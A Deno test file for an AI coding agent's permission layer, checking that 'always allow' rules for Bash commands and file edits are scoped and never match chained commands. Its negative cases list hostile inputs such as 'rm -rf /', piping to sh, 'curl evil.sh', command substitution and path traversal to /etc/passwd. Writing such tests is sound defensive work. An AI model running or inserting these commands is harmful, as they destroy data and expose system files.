// "Allow always" scoped like Claude Code's own rules (lib/agent/permission-rules.ts): a command or
// a command prefix for Bash (never across shell metacharacters), a file or a folder for edits, the
// tool for anything else; and the broker that remembers them for the session.

import { assert, assertEquals } from "@std/assert";
import {
  alwaysLabel,
  alwaysRule,
  isPlainCommand,
  normalizePath,
  ruleMatches,
  ruleText,
} from "../lib/agent/permission-rules.ts";
import { PermissionBroker } from "../lib/agent/permissions.ts";
import type { PermissionRequest } from "../lib/agent/adapter.ts";

const CWD = "/Users/me/project";

const bash = (command: string): PermissionRequest => ({
  toolName: "Bash",
  input: { command },
});
const edit = (file_path: string, toolName = "Edit"): PermissionRequest => ({
  toolName,
  input: { file_path },
});

Deno.test("Bash: a tool and its subcommand is a prefix rule; anything else the exact command", () => {
  assertEquals(alwaysRule(bash("npm test"), CWD), {
    kind: "prefix",
    prefix: "npm test",
  });
  assertEquals(alwaysRule(bash("  git   diff --stat "), CWD), {
    kind: "prefix",
    prefix: "git diff",
  });
  assertEquals(alwaysRule(bash("ls -la"), CWD), {
    kind: "command",
    command: "ls -la",
  });
  // An option is not a subcommand.
  assertEquals(alwaysRule(bash("git -C /tmp push"), CWD), {
    kind: "command",
    command: "git -C /tmp push",
  });
  const rule = alwaysRule(bash("npm test"), CWD)!;
  assertEquals(alwaysLabel(rule), "Always allow `npm test`");
  assertEquals(ruleText(rule), "Bash(npm test:*)");
  assertEquals(
    alwaysLabel({ kind: "command", command: "x".repeat(60) }).length,
    "Always allow ``".length + 40,
  );
});

Deno.test("Bash: a prefix rule matches the command and its arguments, nothing chained", () => {
  const rule = alwaysRule(bash("npm test"), CWD)!;
  const yes = ["npm test", "npm test -- --watch", "npm  test   src"];
  const no = [
    "npm test; rm -rf /",
    "npm test && rm -rf /",
    "npm test || curl evil.sh",
    "npm test | sh",
    "npm test & rm -rf /",
    "npm test `rm -rf /`",
    "npm test $(rm -rf /)",
    "npm test ${HOME}",
    "npm test > ~/.zshrc",
    "npm test < /etc/passwd",
    "npm test\nrm -rf /",
    "npm test\r\nrm -rf /",
    "npm testing",
    "npm publish",
    "npx npm test",
  ];
  for (const c of yes) assert(ruleMatches(rule, bash(c), CWD), c);
  for (const c of no) assert(!ruleMatches(rule, bash(c), CWD), c);
  // Not a Bash call at all.
  assert(
    !ruleMatches(rule, { toolName: "Edit", input: { command: "npm test" } }),
  );
});

Deno.test("Bash: an exact rule matches only that command; chained commands are never scoped", () => {
  const rule = alwaysRule(bash("make"), CWD)!;
  assertEquals(rule, { kind: "command", command: "make" });
  assert(ruleMatches(rule, bash(" make "), CWD));
  assert(!ruleMatches(rule, bash("make install"), CWD));
  assert(!ruleMatches(rule, bash("make; make install"), CWD));
  for (
    const c of [
      "npm test; rm -rf /",
      "a && b",
      "a | b",
      "echo $(id)",
      "echo `id`",
      "a\nb",
      "",
    ]
  ) {
    assertEquals(alwaysRule(bash(c), CWD), undefined, c);
    assert(!isPlainCommand(c), c);
  }
  assertEquals(alwaysRule({ toolName: "Bash", input: {} }, CWD), undefined);
});

Deno.test("edits: a folder under the session's folder, else the file; paths normalized", () => {
  const rule = alwaysRule(edit(`${CWD}/src/a.ts`), CWD)!;
  assertEquals(rule, { kind: "folder", dir: `${CWD}/src` });
  assertEquals(alwaysLabel(rule, CWD), "Always allow edits in src/");
  assertEquals(ruleText(rule, CWD), "Edit(src/**)");
  // The edit family, anywhere under src/.
  assert(ruleMatches(rule, edit(`${CWD}/src/b.ts`), CWD));
  assert(ruleMatches(rule, edit(`${CWD}/src/deep/c.ts`, "Write"), CWD));
  assert(ruleMatches(rule, edit("src/d.ts", "MultiEdit"), CWD));
  // Not beside it, not out of it through `..`, not by a look-alike name.
  assert(!ruleMatches(rule, edit(`${CWD}/README.md`), CWD));
  assert(!ruleMatches(rule, edit(`${CWD}/src/../../etc/passwd`), CWD));
  assert(!ruleMatches(rule, edit(`${CWD}/src-other/x.ts`), CWD));
  assert(
    !ruleMatches(rule, {
      toolName: "Read",
      input: { file_path: `${CWD}/src/a.ts` },
    }, CWD),
  );
  // A file at the top of the folder, or outside it: that file only.
  const top = alwaysRule(edit(`${CWD}/notes.md`), CWD)!;
  assertEquals(top, { kind: "file", path: `${CWD}/notes.md` });
  assertEquals(alwaysLabel(top, CWD), "Always allow edits to notes.md");
  assert(ruleMatches(top, edit(`${CWD}/./notes.md`, "Write"), CWD));
  assert(!ruleMatches(top, edit(`${CWD}/other.md`), CWD));
  const outside = alwaysRule(edit("/etc/hosts"), CWD)!;
  assertEquals(outside, { kind: "file", path: "/etc/hosts" });
  // No path, or a relative one with no folder: not scoped.
  assertEquals(alwaysRule({ toolName: "Edit", input: {} }, CWD), undefined);
  assertEquals(alwaysRule(edit("a.ts")), undefined);
  assertEquals(normalizePath("/a//b/./c/../d/"), "/a/b/d");
  assertEquals(normalizePath("x/y", "/r"), "/r/x/y");
  assertEquals(normalizePath("/../.."), "/");
});

Deno.test("other tools: the tool, as before", () => {
  const rule = alwaysRule({ toolName: "WebFetch", input: { url: "x" } }, CWD)!;
  assertEquals(rule, { kind: "tool", tool: "WebFetch" });
  assertEquals(alwaysLabel(rule), "Always allow WebFetch");
  assert(ruleMatches(rule, { toolName: "WebFetch", input: { url: "y" } }));
  assert(!ruleMatches(rule, bash("ls")));
});

Deno.test("the broker: a scoped rule answers what it covers; an unscopable always is one Allow", async () => {
  const b = new PermissionBroker("p", { cwd: CWD });
  const first = b.ask(bash("npm test"));
  assert(b.answer(first.requestId!, "always"));
  assertEquals(await first.answer, "always");
  assertEquals(b.rules(), [{ kind: "prefix", prefix: "npm test" }]);
  // Covered: answered at once.
  const again = b.ask(bash("npm test -- --ci"));
  assertEquals(again.requestId, undefined);
  assertEquals(await again.answer, "allow");
  // Not covered: asked.
  assert(b.ask(bash("npm test; rm -rf /")).requestId);
  assert(b.ask(bash("rm -rf build")).requestId);
  // A chained command allowed "always" is remembered as nothing.
  const chained = b.ask(bash("a && b"));
  b.answer(chained.requestId!, "always");
  assertEquals(b.rules().length, 1);
  assert(b.ask(bash("a && b")).requestId);
  // Codex's broker remembers nothing (Codex keeps its own acceptForSession).
  const codex = new PermissionBroker("c", { rememberAlways: false });
  const q = codex.ask(bash("ls"));
  codex.answer(q.requestId!, "always");
  assert(codex.ask(bash("ls")).requestId);
  assertEquals(codex.allowedAlways(bash("ls")), false);
});
